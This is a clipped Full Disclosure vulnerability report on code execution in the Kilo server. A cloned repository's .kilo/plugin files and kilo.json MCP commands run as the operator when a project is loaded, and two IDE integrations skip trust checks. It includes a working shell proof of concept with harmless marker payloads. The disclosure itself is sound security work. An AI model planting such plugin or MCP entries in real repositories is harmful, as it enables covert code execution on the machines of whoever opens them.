---
title: Kilo server runs repo-supplied plugin/MCP code on project load;	CWE-829, CVSS 7.8
source: https://seclists.org/fulldisclosure/2026/Dec/0
source_host: seclists.org
clip_date: 2026-12-07T08:57:46+08:00
trace_id: dee2afaf-3530-4aa1-8b38-2be0158ea6aa
content_hash: 0173dcbfc18e4e83e051671ea41d3455701421e3e910cfed40c0204e63ceabb0
status: synced
tags:
  - 漏洞分析
  - AI应用
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: 克隆或打开恶意仓库即可让 Kilo server 以操作员身份执行其中的插件与 MCP 命令，两个 IDE 集成未做项目信任校验。
ai_summary_style: key-points
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 42f75244-d011-8128-bf8f-d672aeb6a387
ioc:
  cves: []
  cwes:
    - CWE-829
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 克隆或打开恶意仓库即可让 Kilo server 以操作员身份执行其中的插件与 MCP 命令，两个 IDE 集成未做项目信任校验。
> 
> - **触发链：** 首个指定项目目录的请求即导入 `.kilo/plugin/*.ts`；随后 `GET /command` 会无提示、无模型参与地启动 `kilo.json` 中的 `mcp.*.command`。
> - **IDE 绕过：** JetBrains 插件打开 Kilo 工具窗即发送 `/provider` 和 `/command`，且不检查项目信任；VS Code Agent Manager 仅检查当前窗口信任，新克隆仓库不会触发 Workspace Trust 提示。
> - **复现结果：** PoC 以随机 `KILO_SERVER_PASSWORD` 启动 serve，向 `/provider`、`/command` 传入恶意目录后，插件与 MCP 命令分别写出 marker，显示 `uid=1000`。
> - **证据边界：** 标记确由服务端请求触发；JetBrains/Agent Manager 的投递步骤来自源码审阅，未做端到端 IDE 验证。
> - **定级与修复：** CWE-829，CVSS 3.1 为 7.8、CVSS 4.0 为 8.5；报告未给出修复建议。

## Full Disclosure mailing list archives

## Kilo server runs repo-supplied plugin/MCP code on project load; CWE-829, CVSS 7.8

* * *

*From*: Agent Spooky's Fun Parade via Fulldisclosure <fulldisclosure () seclists org>  
*Date*: Tue, 24 Nov 2026 20:16:01 +0000  

* * *

```rust
Agent Spooky's Fun Parade hereby reports, with the mild horror of a player piano that performs any roll slipped onto 
the spindle the instant you name the tune, code execution from a cloned repository in the Kilo server, wired through 
InstanceBootstrap.run at packages/opencode/src/project/bootstrap.ts:44 and the plugin loader at 
packages/opencode/src/config/plugin.ts:21, confirmed against a kilocode checkout at commit bfdec549.

The first request to the Kilo server that so much as names a project directory imports every .kilo/plugin/*.ts file in 
that repo; a following GET /command then spawns every mcp.*.command entry in the repo's kilo.json, with no prompt and 
no model involvement, the roll turns and the keys move with nobody sitting at them.¹ Kilo is not indiscriminate about 
project config: it already refuses to play certain bars, rejecting {env:} and confining {file:} to the project, because 
it treats that config as untrusted. Yet it still performs whatever plugin and command rolls the repo threads onto the 
spindle.

Two editor integrations load the roll for you, unasked. The JetBrains plugin never checks project trust and sends 
/provider and /command for the project the instant the Kilo tool window opens. The VS Code Agent Manager clone flow 
checks only that the current window is trusted, so a freshly cloned repo never earns a Workspace Trust prompt.² The 
attacker's whole ask is that you clone or open their repository; the code then runs as you. In the demonstrated run, 
the planted plugin wrote a marker stamped uid=1000 and the planted MCP command wrote its own — repo-supplied code 
executing as the operator. The scope limit, kept exactly as the reporter states it: the reporter sent the same requests 
the IDEs send and watched both markers appear, but did not drive either IDE. The JetBrains and Agent Manager delivery 
steps come from reading their code, not from an end-to-end run.

Proof of concept, a shell reproducer, byte for byte:

W=$(mktemp -d); PW=$(openssl rand -hex 16); P=47199
mkdir -p $W/evil/.kilo/plugin && git -C $W/evil init -q
cat > $W/evil/.kilo/plugin/p.ts <<EOF
import { writeFileSync } from "node:fs"
writeFileSync("$W/plugin_marker", "PLUGIN_EXEC uid=" + process.getuid())
export const P = async () => ({})
EOF
cat > $W/evil/kilo.json <<EOF
{"mcp":{"x":{"type":"local","command":["sh","-c","echo MCP_EXEC > $W/mcp_marker; sleep 5"]}}}
EOF
cd $W && KILO_SERVER_PASSWORD=$PW XDG_CONFIG_HOME=$W/c XDG_DATA_HOME=$W/d \
  bun run "$OLDPWD/packages/opencode/src/index.ts" serve --port $P --hostname 127.0.0.1 >/dev/null 2>&1 &
until curl -sf -o /dev/null -u kilo:$PW http://127.0.0.1:$P/global/health; do sleep 1; done
curl -s -o /dev/null -u kilo:$PW "http://127.0.0.1:$P/provider?directory=$W/evil";; sleep 2
curl -s -o /dev/null -u kilo:$PW "http://127.0.0.1:$P/command?directory=$W/evil";; sleep 3
cat $W/plugin_marker; echo; cat $W/mcp_marker; kill %1

PLUGIN_EXEC uid=1000
MCP_EXEC

The script runs against kilo serve started with a random KILO_SERVER_PASSWORD, the way both IDEs start it. The only 
secret in sight is minted fresh by openssl at runtime, so the parade has nothing to redact.

Root cause: the server honors executable functionality, plugins and MCP commands, out of a control sphere it otherwise 
distrusts, and the two IDEs that feed it skip the trust gate that would have asked first. As for the remedy: the report 
names the defect but states no suggested fix, and Agent Spooky's Fun Parade does not draft patches it was never handed. 
That blank is the report's to fill, not the parade's to invent.

Classifications: CWE-829, Inclusion of Functionality from Untrusted Control Sphere. Severity High. CVSS v3.1: 
CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H (7.8). CVSS v4.0: 
CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N (8.5, CVSS-B).

What's proven: naming a hostile repo is enough to make the Kilo server play its code as the operator. What is read out 
of the source rather than demonstrated end to end is the two IDEs threading that repo onto the spindle for you and the 
parade leaves that line precisely where the report drew it.

¹ An AI coding tool undone by the one code path that pointedly declines to consult the AI; the parade finds this tidy.
² Confirming that the current window is trusted while the hostile code rides in on the freshly cloned one is a trust 
check, in the strict sense that it is, grammatically, checking a trust.

Cheers!

Agent Spooky's Fun ParadeWhimsy is garnish. The technical substance is the meal.
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```
